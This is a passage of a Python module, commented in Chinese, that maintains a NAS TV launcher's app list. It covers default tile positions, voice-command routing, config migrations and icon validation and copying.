# 三个默认应用的首装位置（5×4 网格的左上角坐标）：第三排，左上起依次是
# 影视TV、相册、直播。这是用户 2026-12-12 定下的首装观感——片子居中偏下，
# 视线落点舒服。以前三个默认项都不带 pos，plan_home_grid 按行优先把它们
# 塞到第一排，真机首装一打开就是「贴着屏幕顶，下面空一大片」。
DEFAULT_TV_APP_POS = {"影视TV": [0, 2], "相册": [1, 2], "直播": [2, 2]}

# 每条记录的来源：default = 随包自带的三个；user = 用户在面板里点「添加」的。
# 清单是用户的记录，扫描 / 重启 / 升级都不许自己加、也不许自己删。
TV_ENTRY_DEFAULT = "default"
TV_ENTRY_USER = "user"


def default_tv_app_entries():
    """三个默认应用的清单条目（每次返回新对象，调用方可随意改）。"""
    # 影视TV 是我们自己发的原生客户端（遥控器手感 / 硬解 / 直连原画）；
    # 直播是原生内嵌窗口（mpv --wid 进窗口 + 复刻网页菜单），不走 8765 网页版；
    # 相册是本地后端。三者的部署都在 ensure_tv_session() 里完成。
    return [
        {"name": "影视TV", "type": "native", "cmd": MEDIA_TV_RUN,
         "icon": "media.png", "added_by": TV_ENTRY_DEFAULT,
         "pos": list(DEFAULT_TV_APP_POS["影视TV"]),
         "voice": default_voice_decl("影视TV")},
        {"name": "直播", "type": "native", "cmd": LIVE_NATIVE_RUN,
         "icon": "live.png", "added_by": TV_ENTRY_DEFAULT,
         "pos": list(DEFAULT_TV_APP_POS["直播"]),
         "voice": default_voice_decl("直播")},
        {"name": "相册", "url": "http://127.0.0.1:%d/" % C_PORTS.ALBUM,
         "icon": "photos.png", "added_by": TV_ENTRY_DEFAULT,
         "pos": list(DEFAULT_TV_APP_POS["相册"])},
    ]


# 内置应用自己的语音声明。它们是这套接口的第一批用户——桌面代码里没有
# 任何一行写着「影视TV/音乐tv/直播」，全靠下面这几条声明路由，所以第三方
# 应用能做的事，内置应用也走同一条路（见 fnos_tv_voice_registry.py 的注释）。
DEFAULT_VOICE_DECLS = {
    "影视TV": {
        "kinds": ["video"],
        "keywords": ["影视", "电影", "电视剧", "剧集", "影片", "片子"],
        "detect": ["media-tv"],
        "search": {
            "args": ["--search", "{q}", "--autoplay"],
            "socket": "/tmp/fnos-tv-mediatv-{uid}.sock",
            "payload": {"search": "{q}", "autoplay": True},
            "timeout": 6,
        },
    },
    "直播": {
        "kinds": ["live"],
        "keywords": ["直播", "频道", "电视台", "央视", "卫视"],
        "detect": ["live-native", "fnos-tv-live"],
        "search": {"args": ["--channel", "{q}"]},
    },
    "音乐tv": {
        "kinds": ["music"],
        "keywords": ["歌曲", "歌", "音乐", "歌手", "专辑", "听歌", "单曲"],
        "detect": ["voice-music", "fn-music-tv", "music_voice"],
        "search": {
            "run": "/usr/local/bin/fnos-tv-voice-music.py",
            "args": ["--query", "{q}"],
            "socket": "/tmp/fnos-tv-music-{uid}.sock",
            "payload": {"query": "{q}"},
            "timeout": 30,
        },
        "roam": {
            # 「随机漫游」是应用首页那张绿卡的名字，用户照着念是常态；
            # 早前只有「随便放/来首歌」六个词，说「随机漫游」根本进不去。
            "words": ["随机漫游", "随机播放", "随机听", "漫游", "随便放",
                      "随便听", "随便来点", "随便播", "放首歌", "来首歌",
                      "来点音乐", "放点歌"],
            "run": "/usr/local/bin/fnos-tv-voice-music.py",
            "args": ["--roam"],
            "socket": "/tmp/fnos-tv-music-{uid}.sock",
            "payload": {"roam": True},
            "timeout": 8,
        },
        "pages": {
            "favorites": {
                "words": ["我的收藏", "收藏", "我喜欢的歌", "红心歌单"],
                "run": "/usr/local/bin/fnos-tv-voice-music.py",
                "args": ["--page", "favorites"],
                "socket": "/tmp/fnos-tv-music-{uid}.sock",
                "payload": {"page": "favorites"},
                # 「播放我收藏的歌曲」：同一页打开后直接开播，不用用户再按
                "play": {"args": ["--play"], "payload": {"play": True}},
                "timeout": 8,
            },
            "daily": {
                "words": ["每日推荐", "今天听什么", "每日歌单"],
                "run": "/usr/local/bin/fnos-tv-voice-music.py",
                "args": ["--page", "daily"],
                "socket": "/tmp/fnos-tv-music-{uid}.sock",
                "payload": {"page": "daily"},
                "play": {"args": ["--play"], "payload": {"play": True}},
                "timeout": 8,
            },
        },
    },
}


def default_voice_decl(name):
    """内置应用名对应的声明（深拷贝，避免调用方改到常量）。"""
    raw = DEFAULT_VOICE_DECLS.get(name)
    if not raw:
        return None
    if voice_registry is None:
        return json.loads(json.dumps(raw, ensure_ascii=False))
    return voice_registry.normalize_voice(
        json.loads(json.dumps(raw, ensure_ascii=False)), name)


def _fill_voice_roam_words(voice, default_roam):
    """把默认声明里 roam 的词表并进老声明（只增不减）。

    「随机漫游」是音乐应用首页那张卡的名字，用户照着念是常态；2.7.13 才把它
    和「随机播放/漫游」加进词表。清单里存的是安装当时的六个词，不合并的话
    升级完用户说「随机漫游」还是只把应用打开。用户自己加的词保留在后面。
    """
    if not isinstance(voice, dict) or not isinstance(default_roam, dict):
        return False
    want = default_roam.get("words")
    roam = voice.get("roam")
    if not want or not isinstance(roam, dict):
        return False                    # 用户明确没声明 roam，不凭空塞
    have = roam.get("words")
    if not isinstance(have, list):
        have = []
    added = [w for w in want if isinstance(w, str) and w and w not in have]
    if not added:
        return False
    roam["words"] = have + added
    return True


def _fill_voice_play(voice, default_pages):
    """把默认声明里各页的 play 参数补进已有声明（只补缺，不覆盖用户写法）。"""
    if not isinstance(voice, dict) or not isinstance(default_pages, dict):
        return False
    pages = voice.get("pages")
    if not isinstance(pages, dict):
        return False
    touched = False
    for name, page in pages.items():
        want = default_pages.get(name) or {}
        want_play = want.get("play") if isinstance(want, dict) else None
        if not want_play or not isinstance(page, dict) or page.get("play"):
            continue
        page["play"] = want_play
        touched = True
    return touched


def ensure_voice_decls():
    """给老清单里的内置应用补上语音声明（一次性、幂等）。

    2.5.0 之前清单里没有 voice 字段，启动器只能靠写死的名字分支。补上之后
    内置应用和第三方应用走同一条声明式路径；用户自己删掉的声明不强行加回
    （只在完全没有该字段时补）。
    """
    try:
        with open(TV_APPS_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return False
    apps = data.get("apps")
    if not isinstance(apps, list):
        return False
    changed = []
    for app in apps:
        if not isinstance(app, dict):
            continue
        name = str(app.get("name") or "").strip()
        if name not in DEFAULT_VOICE_DECLS:
            continue
        decl = default_voice_decl(name)
        if not decl:
            continue
        if "voice" not in app:
            app["voice"] = decl
            changed.append(name)
            continue
        # 已有声明也要往前补：老清单里「我的收藏」只有「打开页」，
        # 缺 "play" 就永远开不了播（「播放我收藏的歌」只开页那半个毛病）。
        if _fill_voice_play(app.get("voice"), decl.get("pages") or {}):
            changed.append(name)
        if _fill_voice_roam_words(app.get("voice"), decl.get("roam") or {}):
            if name not in changed:
                changed.append(name)
    if not changed:
        return False
    try:
        with _TV_APPS_LOCK:
            atomic_write(TV_APPS_CONF, json.dumps(data, ensure_ascii=False, indent=2),
                         mode=0o644)
            sync_tv_conf_mirror()
    except OSError as exc:
        log("补语音声明失败：%r" % (exc,))
        return False
    log("已给内置应用补语音声明：%s" % "、".join(changed))
    return True


def default_tv_apps():
    return {
        "schema": TV_APPS_SCHEMA,
        # 全新安装写出来的就是精简格式，直接带上「已收敛」标记。不写的话，
        # 用户加完应用、下一轮 sync 会按「老清单没收敛」把清单清回三个默认项
        # （第 9 项真机踩过：装完 2.4.0 加三个应用，60 秒后全没了）。
        "slim_migrated": True,
        "nas_url": "",
        "hwaccel": True,
        "home": list(DEFAULT_TV_APP_NAMES),
        "apps": default_tv_app_entries(),
    }


def migrate_tv_apps_schema():
    """把老清单（schema<2）收敛成默认三个应用，只做一次。

    老清单里的条目几乎都是 discover 自动扫进来的：用户装个应用就在电视上多
    一块磁贴，卸了又少一块，名字和图标还会随应用升级变化。精简版改成「只有
    手动添加的才出现」，所以老清单必须收一次，否则升级完还是三十多个。
    收之前整份备份成 tv_apps.json.v1.bak：万一是用户自己手写的条目，还在。
    """
    try:
        with open(TV_APPS_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return False
    if not isinstance(data, dict):
        return False
    if data.get("slim_migrated"):
        return False
    old_apps = data.get("apps") if isinstance(data.get("apps"), list) else []
    old_names = [a.get("name") for a in old_apps
                 if isinstance(a, dict) and a.get("name")]
    bak = TV_APPS_CONF + ".v1.bak"
    if not os.path.exists(bak):
        try:
            shutil.copyfile(TV_APPS_CONF, bak)
            os.chmod(bak, 0o644)
        except OSError as exc:
            log("备份老清单失败：%r" % (exc,))
    fresh = default_tv_apps()
    fresh["slim_migrated"] = True
    try:
        atomic_write(TV_APPS_CONF, json.dumps(fresh, ensure_ascii=False, indent=2),
                     mode=0o644)
    except OSError as exc:
        log("收敛老清单失败：%r" % (exc,))
        return False
    dropped = [n for n in old_names if n not in DEFAULT_TV_APP_NAMES]
    log("电视清单已收敛为默认三个应用（%d -> 3），移除 %d 条：%s%s" % (
        len(old_names), len(dropped), "、".join(dropped[:12]),
        " 等" if len(dropped) > 12 else ""))
    log("老清单已备份：%s（要找回某个应用，在面板「电视桌面应用」里重新添加）" % bak)
    return True


def apply_default_positions():
    """给从没拖过的默认应用补上设计排位（第三排那三格）。

    2.7.57 起默认项自带 pos；但已经装了的机器清单里三个默认项没有 pos，
    升级不会重写清单，首装观感就还是「贴着顶上」。这里只补没有 pos 的
    默认项——用户拖过的都带着 pos，一个都不碰。返回补了几条。
    """
    try:
        with open(TV_APPS_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return 0
    if not isinstance(data, dict):
        return 0
    apps = data.get("apps")
    if not isinstance(apps, list):
        return 0
    fixed = 0
    for app in apps:
        if not isinstance(app, dict):
            continue
        name = app.get("name")
        want = DEFAULT_TV_APP_POS.get(name)
        if not want or "pos" in app:
            continue
        app["pos"] = list(want)
        fixed += 1
    if not fixed:
        return 0
    try:
        atomic_write(TV_APPS_CONF, json.dumps(data, ensure_ascii=False, indent=2),
                     mode=0o644)
        sync_tv_conf_mirror()
        log("默认应用补排位：%d 条（影视TV/相册/直播 落在第三排）" % fixed)
    except OSError as exc:
        log("默认应用补排位写盘失败：%r" % (exc,))
        return 0
    return fixed


def ensure_tv_apps_conf():
    """生成 TV 应用清单（首次）；已存在则只做一次版本收敛，不动用户改过的 URL。"""
    if os.path.exists(TV_APPS_CONF):
        try:
            migrate_tv_apps_schema()
        except Exception as exc:                     # noqa: BLE001
            log("清单版本迁移异常：%r" % (exc,))
        try:
            # 2.5.0：老清单里没有 voice 字段，内置应用补上声明，之后启动器
            # 全靠声明路由（写死名字的那几条只在没有声明时兜底）。
            ensure_voice_decls()
        except Exception as exc:                     # noqa: BLE001
            log("补语音声明异常：%r" % (exc,))
        try:
            # 2.7.57：老清单里三个默认项没有 pos，补成第三排的设计排位。
            apply_default_positions()
        except Exception as exc:                     # noqa: BLE001
            log("补默认排位异常：%r" % (exc,))
        sync_tv_conf_mirror()
        return True
    default = default_tv_apps()
    os.makedirs(os.path.dirname(TV_APPS_CONF), exist_ok=True)
    atomic_write(TV_APPS_CONF, json.dumps(default, ensure_ascii=False, indent=2),
                 mode=0o644)
    log("已生成 TV 应用清单：%s（默认三个应用）" % TV_APPS_CONF)
    sync_tv_conf_mirror()
    return True


def sync_tv_conf_mirror():
    """把权威副本派生到 /usr/local/share（0644），供桌面用户读取。"""
    try:
        with open(TV_APPS_CONF, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        try:
            os.chmod("/usr/local/share/fnos-tv", 0o755)
        except OSError:
            pass
        # 镜像只能由权威副本派生（state.publish_mirrors 是唯一写镜像的入口）
        return bool(C_STATE.publish_mirrors("tv_apps", data))
    except (OSError, ValueError) as exc:
        log("TV 应用清单镜像写入失败：%r" % (exc,))
        return False


# 已知的自建 / 内置入口（这些不会出现在 /var/apps 里）
# 内置清单只有一份（契约包）：启动器与面板以前各抄一份，图标/位置/命令
# 全靠手工对齐。这里保留变量名，内容由契约包渲染，pos 由面板自己补。
BUILTIN_TV_APPS = C_APPS.builtin_apps(with_source=True)
for _app in BUILTIN_TV_APPS:
    if _app["name"] in DEFAULT_TV_APP_POS:
        _app.setdefault("pos", list(DEFAULT_TV_APP_POS[_app["name"]]))
# 这些包已经用自建入口接管（不用网关 URL），扫描时跳过。
# trim.media：1.11.31 起网页版「影视」退役，影视TV 原生客户端接管点播；
# 不跳过的话 discover_installed_apps 每次都会把 /v/ 重新扫回「全部应用」。
TV_APPS_SKIP_PKGS = set(C_APPS.SKIP_PKGS)

# 电视入口是否真的可用：NAS 页面按包名查安装目录；本地代理查上游应用。
# 面板里「电视桌面应用」此前是写死清单，装了没有的应用也照列（用户反馈
# 「管理后台的应用和桌面上的对不上」）。这里统一成和启动器一致的可用性判断。
TV_PATH_PKGS = C_APPS.PATH_PKGS
# 同理（见 launcher 的 LOCAL_PROXY_DEPS）：相册 8766 是自带后端，不按 NAS
# 有没有装 trim.photos 判可用性，否则干净机器上相册磁贴会整块消失。
TV_LOCAL_PORT_PKGS = dict(C_APPS.LOCAL_PORT_PKGS)

BUILTIN_BY_NAME = {b["name"]: b for b in BUILTIN_TV_APPS}


# 1.11.31：网页版「影视」退役。影视TV 原生客户端已经完全接管点播，
# 桌面上再留一份 {nas}/v/ 的网页版，等于两个都叫「影视」的磁贴——用户
# 只能靠猜。这里只退役内置那一份（url 就是 {nas}/v/），用户自己加的
# 第三方入口不动。
RETIRED_MEDIA_APP = "影视"
RETIRED_MEDIA_REPLACEMENT = "影视TV"
_RETIRED_MEDIA_URLS = ("{nas}/v/", "{nas}/v", "/v/", "/v")


def retire_legacy_media_entry(apps, home):
    """把网页版「影视」从清单里摘掉，首页那个位置换成「影视TV」。

    返回 (apps, home, removed)。首页必须保序：原来第几个是影视，就第几个
    换影视TV；首页本来没有影视则原样返回，不新增格位。
    """
    if not isinstance(apps, list):
        return apps, home, 0
    kept, removed = [], 0
    for a in apps:
        if not isinstance(a, dict):
            kept.append(a)
            continue
        if (a.get("name") == RETIRED_MEDIA_APP
                and str(a.get("type") or "").strip().lower() != "native"
                and str(a.get("url") or "").strip() in _RETIRED_MEDIA_URLS):
            removed += 1
            continue
        kept.append(a)
    if not isinstance(home, list):
        return kept, home, removed
    names = {a.get("name") for a in kept if isinstance(a, dict)}
    fixed, seen = [], set()
    for n in home:
        if not isinstance(n, str):
            continue
        if n == RETIRED_MEDIA_APP:
            if RETIRED_MEDIA_REPLACEMENT not in names:
                continue          # 原生版不在，无法顶替，直接把这个格位让出去
            n = RETIRED_MEDIA_REPLACEMENT
        if n in seen:
            continue
        seen.add(n)
        fixed.append(n)
    return kept, fixed, removed


def refresh_builtin_entries(apps):
    """把内置/自建条目的定义（url/type/cmd/icon）跟当前代码对齐。

    内置入口是本应用自己发的固定形态：实现从网页站切到本地后端时（如
    文件管理 {nas}/ → 127.0.0.1:8768），老清单里留存的旧 URL 必须跟着
    刷新，否则桌面还会打开旧形态。用户手动添加的第三方条目不在此表内，
    原样保留；首页成员只按名字粘性保留，这里不动 home。

    返回刷新了几个条目。
    """
    changed = 0
    for a in apps:
        if not isinstance(a, dict):
            continue
        builtin = BUILTIN_BY_NAME.get(a.get("name"))
        if not builtin:
            continue
        touched = False
        for key in ("url", "type", "cmd", "icon"):
            if key in builtin:
                if a.get(key) != builtin[key]:
                    a[key] = builtin[key]
                    touched = True
            elif key in a:
                a.pop(key, None)
                touched = True
        if touched:
            changed += 1
    return changed


def tv_pkg_installed(pkg):
    if not pkg:
        return True
    for base in ("/usr/local/apps/@appcenter", "/var/apps"):
        if os.path.isdir(os.path.join(base, pkg)):
            return True
    return False


_PORT_OWNERS = {}
# 端口归属缓存带有效期。早年这里是永久缓存：应用卸载后登记过的端口仍被判
# 「有应用声明」，tv_apps.json 里的死磁贴永远不会被剔除（真机 2026-11-29 实测：
# 卸载 tvinstall-test 后「安装联调测试」一直留在电视全部应用里）。
_PORT_OWNERS_TTL = 30.0


def tv_entry_origin(item, prev=None):
    """条目的来源标记：客户端带来的 > 盘上旧记录 > 视为用户添加。

    盘上旧记录优先于「猜」：面板保存整份清单时不带这个字段，直接按「没带就是
    用户加的」会把三个随包默认项也染成 user，之后没法区分默认和手动添加。
    """
    got = str(item.get("added_by") or "").strip().lower() if isinstance(item, dict) else ""
    if got in (TV_ENTRY_DEFAULT, TV_ENTRY_USER):
        return got
    prev = str(prev or "").strip().lower()
    if prev in (TV_ENTRY_DEFAULT, TV_ENTRY_USER):
        return prev
    return TV_ENTRY_USER


def ensure_entry_origins(apps):
    """给还没有来源标记的老记录补上：默认三件套记 default，其余记 user。

    1.x / 2.4.0 存下来的清单里没有这个字段。不补的话，用户在面板保存一次，
    默认三项就会被当成手动添加记成 user，之后没法区分「随包的」和「我加的」。
    返回补了几条（0 表示不用写盘）。
    """
    fixed = 0
    for a in (apps or []):
        if not isinstance(a, dict):
            continue
        if a.get("added_by") in (TV_ENTRY_DEFAULT, TV_ENTRY_USER):
            continue
        a["added_by"] = (TV_ENTRY_DEFAULT
                         if a.get("name") in DEFAULT_TV_APP_NAMES
                         else TV_ENTRY_USER)
        fixed += 1
    return fixed


def tv_app_key(entry):
    """应用清单的去重键。

    网页条目按 URL 去重（同一个页面挂两个名字没意义）；
    **原生条目没有 url**，早期按 url 去重时所有原生条目 key 都是空串，
    结果只保留第一个、其余被静默丢掉（真机反馈「加第二个原生应用不出现」）。
    """
    if not isinstance(entry, dict):
        return ""
    if str(entry.get("type") or "").strip().lower() == "native":
        return "native:" + str(entry.get("name") or "").strip()
    return str(entry.get("url") or "").strip().rstrip("/").lower()


# 应用在应用中心里改过名，老 tv_apps.json 还留着旧名字。
# 只按 URL 去重的话，会把「新名字 + 有图标」那条丢掉，留下旧名字 +
# 没有图标的那条（真机 2026-11-27：豆包 CLI 早已改名「逗包 CLI」，
# 电视「全部应用」里还是旧名和文字块）。
TV_APP_RENAMES = {
    "豆包 CLI": "逗包 CLI",
}


def _icon_file_present(entry):
    icon = str(entry.get("icon") or "").strip()
    if not icon:
        return False
    path = icon if os.path.isabs(icon) else os.path.join(TV_ASSETS_DIR, icon)
    return os.path.isfile(path)


def migrate_tv_apps(apps):
    """就地改掉旧名字、按去重键合并重复条目。

    返回 (renamed, deduped)。合并时优先保留「图标文件真的在」的那条，
    其余字段（url/cmd/type）保留先出现的那条。
    """
    renamed = 0
    for a in apps:
        if isinstance(a, dict):
            old = str(a.get("name") or "").strip()
            new = TV_APP_RENAMES.get(old)
            if new and new != old:
                a["name"] = new
                renamed += 1
    out, dropped = {}, 0
    for a in apps:
        if not isinstance(a, dict):
            dropped += 1
            continue
        key = tv_app_key(a)
        if not key:
            dropped += 1
            continue
        prev = out.get(key)
        if prev is None:
            out[key] = a
            continue
        if _icon_file_present(a) and not _icon_file_present(prev):
            prev["icon"] = a.get("icon")
        dropped += 1
    if dropped:
        apps[:] = list(out.values())
    return renamed, dropped


def tv_port_installed(port):
    """本机是否有已安装应用监听这个端口（查 /var/apps/*/target/ui/config）。"""
    if not port:
        return False
    hit = _PORT_OWNERS.get(port)
    if hit and (time.monotonic() - hit[1]) < _PORT_OWNERS_TTL:
        return hit[0]
    ok = False
    for cfg in glob.glob("/var/apps/*/target/ui/config"):
        try:
            with open(cfg, encoding="utf-8") as fh:
                ui = json.load(fh)
        except (OSError, ValueError):
            continue
        entries = ui.get(".url") if isinstance(ui, dict) else None
        if not isinstance(entries, dict):
            continue
        for ent in entries.values():
            if isinstance(ent, dict) and str(ent.get("port") or "").strip() == str(port):
                ok = True
                break
        if ok:
            break
    _PORT_OWNERS[port] = (ok, time.monotonic())
    return ok


def tv_entry_available(entry):
    """清单条目的可用性：原生入口（type=native）恒可用，网页入口看目标应用。"""
    if not isinstance(entry, dict):
        return False
    if str(entry.get("type") or "").strip().lower() == "native":
        return bool(str(entry.get("cmd") or "").strip())
    return tv_app_available(entry.get("url"))


def tv_app_available(url):
    u = str(url or "").replace("{nas}", "http://nas.invalid")
    u = u.replace("{nashost}", "nas-host")
    try:
        parts = urlparse(u)
    except ValueError:
        return True
    host = (parts.hostname or "").lower()
    try:
        port = parts.port
    except ValueError:
        port = None
    if host in ("127.0.0.1", "localhost"):
        return tv_pkg_installed(TV_LOCAL_PORT_PKGS.get(port))
    if host == "nas-host" and port:
        # 第三方应用自己的端口（如夸克网盘 18600）：确认本机还有应用声明它
        return tv_port_installed(port)
    path = parts.path or "/"
    for prefix, pkg in TV_PATH_PKGS:
        if path.startswith(prefix):
            return tv_pkg_installed(pkg)
    return True


# 本应用自己的包名/显示名：自动扫描时必须跳过，否则会多出一个
# 「飞牛TV桌面」入口，和内置的「桌面面板」重复。
OWN_APP_NAMES = {"fnos-desktop", "飞牛TV桌面"}


def _app_icon_candidates(ui_dir, tpl):
    """列出应用可能使用的图标文件（按可能性从高到低）。

    ui/config 里的写法很多：icon-{0}.png / icon_{0}.png / images/icon.png / 绝对路径。
    历史上只试了 {0}=256，结果 icon-{0}.png 这种（只有 48/64/128）全被判成
    「没有图标」，电视上就退化成首字方块。
    """
    tpl = str(tpl or "").strip()
    out = []
    if tpl:
        base = tpl if os.path.isabs(tpl) else os.path.join(ui_dir, tpl)
        if "{0}" in base:
            for size in (512, 256, 192, 128, 96, 64, 48, 32):
                out.append(base.replace("{0}", str(size)))
        else:
            out.append(base)
    d = os.path.dirname(out[0]) if out else ui_dir
    picks = []
    try:
        for name in os.listdir(d):
            low = name.lower()
            if not low.endswith((".png", ".jpg", ".jpeg", ".svg", ".ico")):
                continue
            if "icon" in low or "logo" in low:
                picks.append(os.path.join(d, name))
    except OSError:
        picks = []
    picks.sort(key=lambda p: os.path.getsize(p), reverse=True)
    return out + picks


def find_app_icon(pkg_dir, ent):
    """找出某个应用入口对应的图标文件（绝对路径）；找不到返回空串。"""
    ui_dir = os.path.join(pkg_dir, "target", "ui")
    tpl = ent.get("icon") if isinstance(ent, dict) else ""
    for path in _app_icon_candidates(ui_dir, tpl):
        if os.path.isfile(path):
            return path
    return ""


_IMAGE_MAGIC = (
    b"\x89PNG\r\n\x1a\n", b"\xff\xd8\xff", b"GIF87a", b"GIF89a", b"BM",
)
_IMAGE_MAX_BYTES = 5 * 1024 * 1024


def image_file_ok(path):
    """图标准入检查：必须是真图片（按文件头 + 大小上限）。

    面板以 root 运行，icon_src 若不校验内容，就能把 /etc/shadow 或
    etc/desktop.conf（含面板密码）等任意文件拷成 0644 世界可读的
    app_*.png —— 等于任意文件泄露。
    """
    try:
        if not os.path.isfile(path):
            return False
        if os.path.getsize(path) > _IMAGE_MAX_BYTES:
            return False
        with open(path, "rb") as fh:
            head = fh.read(512)
    except OSError:
        return False
    if head.startswith(_IMAGE_MAGIC):
        return True
    low = head.lstrip().lower()
    # SVG（文本）：<svg ...> 或 <?xml ... <svg ...>
    return b"<svg" in low[:256]


def _icon_dst_name(name):
    return "app_%s.png" % hashlib.md5(
        str(name).encode("utf-8")).hexdigest()[:10]


def materialize_app_icon(name, src):
    """把应用图标拷进 assets，返回文件名；失败返回空串。"""
    if not src or not image_file_ok(src):
        return ""
    dst_name = _icon_dst_name(name)
    dst = os.path.join(TV_ASSETS_DIR, dst_name)
    try:
        os.makedirs(TV_ASSETS_DIR, exist_ok=True)
        shutil.copyfile(src, dst)
        os.chmod(dst, 0o644)
        return dst_name
    except OSError:
        return ""


def gateway_thirdparty_names():
    """返回需要 NAS 会话（ost）才能打开的网关应用名字集合。

    判定：发现出来的入口 URL 里带 /cgi/ThirdParty/ —— 这类应用是飞牛统一网关
    反代过去的 iframe 应用，页面本身不认连匿名请求，网关必须凭会话放行，
    没有会话就是一行 "invalid token"。
    """
    names = set()
    try:
        for item in discover_installed_apps():
            url = str(item.get("url") or "")
            if "/cgi/ThirdParty/" in url:
                names.add(item.get("name"))
    except Exception:
        return names
    return names


# 应用中心应用包根目录（可被单测替换）
APP_PKG_ROOT = "/var/apps"


def native_app_icon_source(entry):
    """原生入口（type=native）的图标来源：从 cmd 路径反查应用包。

    原生应用的包图标放在 /var/apps/<pkg>/ICON*.PNG（应用中心布局），
    不在 target/ui 下，_app_icon_candidates 那套找不到，于是「红果TV」这类
    原生入口永远是首字方块（真机 2026-11-16 反馈图标没了）。
    """
    cmd = str(entry.get("cmd") or "") if isinstance(entry, dict) else ""
    m = re.search(r"/@appcenter/([^/]+)/", cmd) or re.search(r"/var/apps/([^/]+)/", cmd)
    if not m:
        return ""
    base = os.path.join(APP_PKG_ROOT, m.group(1))
    cands = []
    for name in ("ICON_512.PNG", "ICON_256.PNG", "ICON_128.PNG", "ICON.PNG",
                 "ICON_512.png", "ICON_256.png", "ICON.png",
                 "icon.png", "logo.png"):
        cands.append(os.path.join(base, name))
    try:
        cands += sorted(glob.glob(os.path.join(base, "target", "ui", "**",
                                               "icon*.*"), recursive=True))
    except OSError:
        pass
    for path in cands:
        if os.path.isfile(path):
            return path
    return ""


# 内置入口 → 应用中心包名（图标/可用性都靠它）
BUILTIN_APP_PKGS = {
    "影视": "trim.media",
    "影视TV": "trim.media",     # 老清单里原生壳叫「影视TV」，名字对不上就没有图标
    "影视原生": "trim.media",
    "音乐": "trim.music",
    "音乐TV": "trim.music",
    "音乐tv": "trim.music",
    "相册": "trim.photos",
}

# 自建原生入口（不是应用中心包，取不到包图标）→ 随包发布的 assets 图标。
# 真机反馈：首页「直播」「影视TV」「音乐tv」是纯色块 + 文字，就是因为
# 1.9.x 的 tv_apps.json 里这三条原生条目压根没有 icon 字段，而补图标逻辑
# 只认应用包，认不出我们自己的脚本，于是跳过、一直画首字方块。
BUILTIN_ICON_ASSETS = {
    re.sub(r"\s+", "", str(item.get("name") or "")).lower(): item["icon"]
    for item in BUILTIN_TV_APPS if item.get("icon")
}
# 老清单里改过名的条目（1.9.x 写「音乐tv」），名字对不上内置表也要认
BUILTIN_ICON_ASSETS.update({"音乐tv": "music.png"})
BUILTIN_ICON_CMDS = (
    ("fnos-tv-media-run", "media.png"),
    ("fn-music-tv-run", "music.png"),
    ("fnos-tv-live-native", "live.png"),
)


def builtin_icon_asset(entry):
    """自建入口的 assets 图标名（文件确实在 assets 里才返回，否则空串）。"""
    if not isinstance(entry, dict):
        return ""
    name = re.sub(r"\s+", "", str(entry.get("name") or "")).lower()
    cand = BUILTIN_ICON_ASSETS.get(name, "")
    if not cand:
        cmd = str(entry.get("cmd") or "")
        for key, asset in BUILTIN_ICON_CMDS:
            if key in cmd:
                cand = asset
                break
    if not cand:
        return ""
    return cand if os.path.isfile(os.path.join(TV_ASSETS_DIR, cand)) else ""

# 包名 → 随包发布的现成图标（优先于应用包里的图，例如红果TV 用 512px 版）
PKG_ASSET_OVERRIDE = {
    "hongguotv": "hongguo.png",
}


def app_pkg_for_entry(entry):
    """条目对应的应用中心包名（取图标的唯一入口）。

    原生条目从 cmd 里看，第三方网页入口从 /cgi/ThirdParty/<pkg>/ 里看，
    内置入口（影视/相册）查映射表。
    """
    if not isinstance(entry, dict):
        return ""
    cmd = str(entry.get("cmd") or "")
    m = (re.search(r"/@appcenter/([^/]+)/", cmd)
         or re.search(r"/var/apps/([^/]+)/", cmd))
    if m:
        return m.group(1)
    url = str(entry.get("url") or "")
    m = re.search(r"/cgi/ThirdParty/([^/]+)/", url)
    if m:
        return m.group(1)
    return BUILTIN_APP_PKGS.get(str(entry.get("name") or "").strip(), "")


def app_pkg_icon(pkg):
    """应用中心包里的自带图标路径。

    优先级很重要：ICON.PNG 才是应用自己带的图标，ICON_256.PNG 可能是应用中心
    生成的占位图（红果TV 就是：ICON.PNG 是真 logo，ICON_256.PNG 是绿底两字）。
    """
    if not pkg:
        return ""
    base = os.path.join(APP_PKG_ROOT, pkg)
    for name in ("ICON.PNG", "ICON.png", "ICON_512.PNG", "ICON_512.png",
                 "ICON_256.PNG", "ICON_256.png", "ICON_128.PNG",
                 "icon.png", "logo.png"):
        path = os.path.join(base, name)
        if os.path.isfile(path):
            return path
    try:
        hits = sorted(glob.glob(os.path.join(base, "target", "ui", "**",
                                             "icon*.*"), recursive=True))
    except OSError:
        hits = []
    return hits[0] if hits else ""


def refresh_entry_icon(entry):
    """把条目的图标对齐到应用自带的真图标（幂等，可反复跑）。"""
    # 内置入口的图标以 BUILTIN_TV_APPS 为准（那是我们自己的品牌图）。不先挡一下，
    # 这里会把「影视TV / 相册 / 音乐」换成应用中心里那个包自带的图标，而同步循环
    # 里的 refresh_builtin_entries 下一轮又换回内置图标 —— 两边每 60 秒互相覆盖
    # 一次，清单和图标文件被无意义地重写（真机 2026-12-08 日志里「已为 3 个应用
    # 补上应用中心图标」每分钟一条，就是这么来的）。
    builtin = BUILTIN_BY_NAME.get(str(entry.get("name") or ""))
    if builtin and builtin.get("icon"):
        want = builtin["icon"]
        if os.path.isfile(os.path.join(TV_ASSETS_DIR, want)):
            if entry.get("icon") != want:
                entry["icon"] = want
                return True
            return False
    pkg = app_pkg_for_entry(entry)
    if not pkg:
        return False
    override = PKG_ASSET_OVERRIDE.get(pkg)
    if override:
        path = os.path.join(TV_ASSETS_DIR, override)
        if os.path.isfile(path):
            if entry.get("icon") != override:
                entry["icon"] = override
                return True
            return False
    src = app_pkg_icon(pkg)
    if not src:
        return False
    want = _icon_dst_name(entry.get("name") or pkg)
    dst = os.path.join(TV_ASSETS_DIR, want)
    # 升级会清掉包文件目录，生成出来的 app_*.png 也可能一起没了；
    # 只比对 icon 字段会漏掉「字段对、文件没了」的情况（真机 2026-11-17）。
    if entry.get("icon") == want and os.path.isfile(dst):
        return False
    name = materialize_app_icon(entry.get("name") or pkg, src)
    if not name:
        return False
    if entry.get("icon") != name or not os.path.isfile(dst):
        entry["icon"] = name
        return True
    return False


def resolve_icon_field(entry):
    """校验条目的 icon 字段，坏了就修/删。

    icon 是 assets 里的文件名。之前后端不做校验，谁写了个不存在的名字
